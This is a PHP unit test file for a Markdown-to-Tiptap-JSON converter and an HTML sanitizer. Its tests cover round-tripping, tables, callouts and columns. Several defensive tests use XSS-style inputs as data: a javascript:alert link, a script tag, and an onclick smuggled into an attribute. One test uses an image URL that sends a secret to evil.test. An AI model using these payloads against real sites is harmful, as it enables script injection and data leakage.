<?php

namespace Tests\Unit;

use App\Support\Html;
use App\Support\PageMarkdown;
use PHPUnit\Framework\TestCase;

/** MCP 2b: Markdown ↔ JSON Tiptap của page. */
class PageMarkdownTest extends TestCase
{
    const SAMPLE = <<<'MD'
# Plan

Some **bold *and italic*** text, ~~old~~, `a_b` and [a link](https://example.com).\
Next line with $x^2 + y_1$ math.

$$\frac{a*b}{c}$$

- one
- two
  - nested

3. third
4. fourth

- [x] done
- [ ] todo

> Quote

```php
echo '$5 and $10';
```

---

| Name | Score |
| --- | --- |
| Ann | 9 \| 10 |

![Chart](/attachments/7)
MD;

    public function test_markdown_becomes_editor_json(): void
    {
        $doc = PageMarkdown::fromMarkdown(self::SAMPLE);
        $types = array_column($doc['content'], 'type');

        $this->assertSame(['heading', 'paragraph', 'blockMath', 'bulletList', 'orderedList', 'taskList', 'blockquote', 'codeBlock', 'horizontalRule', 'table', 'image'], $types);
        $this->assertSame('\frac{a*b}{c}', $doc['content'][2]['attrs']['latex']); // * trong công thức không thành chữ nghiêng
        $this->assertSame(3, $doc['content'][4]['attrs']['start']);
        $this->assertSame([true, false], array_map(fn ($i) => $i['attrs']['checked'], $doc['content'][5]['content']));
        $this->assertSame('php', $doc['content'][7]['attrs']['language']);
        $this->assertSame("echo '\$5 and \$10';", $doc['content'][7]['content'][0]['text']); // $ trong code giữ nguyên
        $this->assertSame('tableHeader', $doc['content'][9]['content'][0]['content'][0]['type']);

        $para = $doc['content'][1]['content'];
        $this->assertContains('hardBreak', array_column($para, 'type'));
        $this->assertSame('x^2 + y_1', collect($para)->firstWhere('type', 'inlineMath')['attrs']['latex']);
        $this->assertSame([['type' => 'bold'], ['type' => 'italic']], collect($para)->firstWhere('text', 'and italic')['marks']);
    }

    public function test_round_trip_keeps_the_markdown(): void
    {
        $once = PageMarkdown::toMarkdown(PageMarkdown::fromMarkdown(self::SAMPLE));
        $twice = PageMarkdown::toMarkdown(PageMarkdown::fromMarkdown($once));

        $this->assertSame($once, $twice);
        $this->assertSame(PageMarkdown::fromMarkdown(self::SAMPLE), PageMarkdown::fromMarkdown($once));
        $this->assertStringContainsString('**bold *and italic***', $once);
        $this->assertStringContainsString('- [x] done', $once);
        $this->assertStringContainsString('| Ann | 9 \| 10 |', $once);
    }

    public function test_unsafe_links_and_images_are_dropped(): void
    {
        $doc = PageMarkdown::fromMarkdown('[x](javascript:alert(1)) ![y](data:image/png;base64,AA) <script>bad()</script>');
        $json = json_encode($doc);

        $this->assertStringNotContainsString('javascript:', $json);
        $this->assertStringNotContainsString('data:image', $json);
        $this->assertStringNotContainsString('"marks"', $json);
        $this->assertStringContainsString('<script>bad()</script>', $doc['content'][0]['content'][0]['text']); // HTML là chữ
    }

    public function test_review_fixes_keep_editor_schema_and_safety(): void
    {
        // Ảnh ngoài thành link phải bấm, không tự tải khi mở page
        $ext = PageMarkdown::fromMarkdown('![leak](https://evil.test/c?d=secret)')['content'][0]['content'][0];
        $this->assertSame(['text', 'link'], [$ext['type'], $ext['marks'][0]['type']]);

        // Mục danh sách luôn bắt đầu bằng đoạn văn; code không mang mark khác
        $items = PageMarkdown::fromMarkdown("- > quote\n- ![a](/attachments/3)\n- **`x`**")['content'][0]['content'];
        $this->assertSame(['paragraph', 'paragraph', 'paragraph'], array_map(fn ($i) => $i['content'][0]['type'], $items));
        $this->assertSame([['type' => 'code']], $items[2]['content'][0]['content'][0]['marks']);

        // | trong code ở ô bảng; đoạn văn mở đầu như cú pháp khối
        $cell = ['type' => 'tableHeader', 'content' => [['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => 'a|b', 'marks' => [['type' => 'code']]]]]]];
        $doc = ['type' => 'doc', 'content' => [
            ['type' => 'table', 'content' => [['type' => 'tableRow', 'content' => [$cell]]]],
            ['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => '# not a heading']]],
            ['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => '1. not a list']]],
        ]];
        $md = PageMarkdown::toMarkdown($doc);
        $this->assertStringContainsString('`a\|b`', $md);
        $this->assertSame(['table', 'paragraph', 'paragraph'], array_column(PageMarkdown::fromMarkdown($md)['content'], 'type'));

        // $$ trong khối code không ăn mất hàng rào; ký tự giữ chỗ lạ bị bỏ
        $code = PageMarkdown::fromMarkdown("```\n$$\n```\n\ntext $$ x\u{E000}9\u{E001}")['content'];
        $this->assertSame(['codeBlock', 'paragraph'], array_column($code, 'type'));

        // Lồng quá sâu bị cắt
        $this->assertLessThan(15, substr_count(json_encode(PageMarkdown::fromMarkdown(str_repeat('> ', 300).'x')), 'blockquote'));
    }

    public function test_unknown_nodes_and_plain_text(): void
    {
        $doc = ['type' => 'doc', 'content' => [
            ['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => 'Hi '], ['type' => 'mention', 'attrs' => ['id' => 1, 'label' => 'Ann']],
                ['type' => 'text', 'text' => ' noted', 'marks' => [['type' => 'comment', 'attrs' => ['thread' => 'x']], ['type' => 'highlight']]]]],
            ['type' => 'somethingNew', 'content' => [['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => 'kept']]]]],
            ['type' => 'paragraph'],
        ]];

        $this->assertSame("Hi @Ann noted\n\nkept\n", PageMarkdown::toMarkdown($doc));
        $this->assertSame("Hi @Ann noted\nkept", PageMarkdown::text($doc));
        $this->assertSame("\n", PageMarkdown::toMarkdown(null));
    }

    public function test_table_colwidth_is_sanitized_in_html_and_exported_cleanly_in_markdown(): void
    {
        $clean = Html::clean('<table><tbody><tr><th colwidth="240">Col A</th><th colwidth="120,180">Col B</th><td colwidth="0">Zero</td><td colwidth="200px;onclick=1">Bad</td></tr></tbody></table>');
        $this->assertStringContainsString('colwidth="240"', $clean);
        $this->assertStringContainsString('colwidth="120,180"', $clean);
        $this->assertStringNotContainsString('colwidth="0"', $clean);
        $this->assertStringNotContainsString('onclick', $clean);

        $doc = ['type' => 'doc', 'content' => [
            ['type' => 'table', 'content' => [
                ['type' => 'tableRow', 'content' => [
                    ['type' => 'tableHeader', 'attrs' => ['colspan' => 1, 'rowspan' => 1, 'colwidth' => [240]], 'content' => [['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => 'Name']]]]],
                    ['type' => 'tableHeader', 'attrs' => ['colspan' => 1, 'rowspan' => 1, 'colwidth' => [320]], 'content' => [['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => 'Link']]]]],
                ]],
                ['type' => 'tableRow', 'content' => [
                    ['type' => 'tableCell', 'attrs' => ['colspan' => 1, 'rowspan' => 1, 'colwidth' => [240]], 'content' => [['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => 'Alpha']]]]],
                    ['type' => 'tableCell', 'attrs' => ['colspan' => 1, 'rowspan' => 1, 'colwidth' => [320]], 'content' => [['type' => 'paragraph', 'content' => [['type' => 'text', 'text' => 'https://example.com']]]]],
                ]],
            ]],
        ]];
        $md = PageMarkdown::toMarkdown($doc);
        $this->assertStringContainsString('| Name | Link |', $md);
        $this->assertStringContainsString('| Alpha | https://example.com |', $md);
        $this->assertStringNotContainsString('colwidth', $md);
    }

    public function test_callout_round_trips_github_alerts_and_html_clean(): void
    {
        foreach (['note', 'tip', 'warning', 'caution'] as $kind) {
            $md = '> [!'.strtoupper($kind)."]\n> Important **{$kind}** line\n";
            $doc = PageMarkdown::fromMarkdown($md);
            $this->assertSame('callout', $doc['content'][0]['type']);
            $this->assertSame($kind, $doc['content'][0]['attrs']['kind']);
            $this->assertSame($md, PageMarkdown::toMarkdown($doc));
        }

        $clean = Html::clean('<div data-type="callout" data-callout="warning"><p>Watch out</p></div><div data-type="callout" data-callout="hack"><p>Bad</p></div>');
        $this->assertStringContainsString('data-type="callout" data-callout="warning"', $clean);
        $this->assertStringNotContainsString('data-callout="hack"', $clean);
    }

    public function test_table_alignment_and_cell_bg_round_trip_and_sanitize(): void
    {
        $md = "| Left | Center | Right |\n| :--- | :---: | ---: |\n| A | B | C |\n";
        $doc = PageMarkdown::fromMarkdown($md);
        $head = $doc['content'][0]['content'][0]['content'];
        $this->assertSame(['left', 'center', 'right'], array_map(fn ($c) => $c['attrs']['align'] ?? null, $head));
        $this->assertSame($md, PageMarkdown::toMarkdown($doc));

        $clean = Html::clean('<table><tbody><tr><th data-align="center" data-bg="blue">H</th><td data-align="justify" data-bg="neon">B</td></tr></tbody></table>');
        $this->assertStringContainsString('data-align="center"', $clean);
        $this->assertStringContainsString('data-bg="blue"', $clean);
        $this->assertStringNotContainsString('justify', $clean);
        $this->assertStringNotContainsString('neon', $clean);
    }

    public function test_columns_round_trip_in_markdown_and_sanitize_in_html(): void
    {
        $md = "<!-- columns -->\n\n<!-- column -->\n\nLeft **text**\n\n<!-- column -->\n\nRight *text*\n\n<!-- /columns -->\n";
        $doc = PageMarkdown::fromMarkdown($md);
        $this->assertSame('columns', $doc['content'][0]['type']);
        $this->assertSame(2, $doc['content'][0]['attrs']['cols']);
        $this->assertCount(2, $doc['content'][0]['content']);
        $this->assertSame($md, PageMarkdown::toMarkdown($doc));

        $clean = Html::clean('<div data-type="columns" data-cols="3"><div data-type="column"><p>A</p></div></div><div data-type="columns" data-cols="9"><p>X</p></div>');
        $this->assertStringContainsString('data-type="columns" data-cols="3"', $clean);
        $this->assertStringContainsString('data-type="column"', $clean);
        $this->assertStringNotContainsString('data-cols="9"', $clean);
    }
}
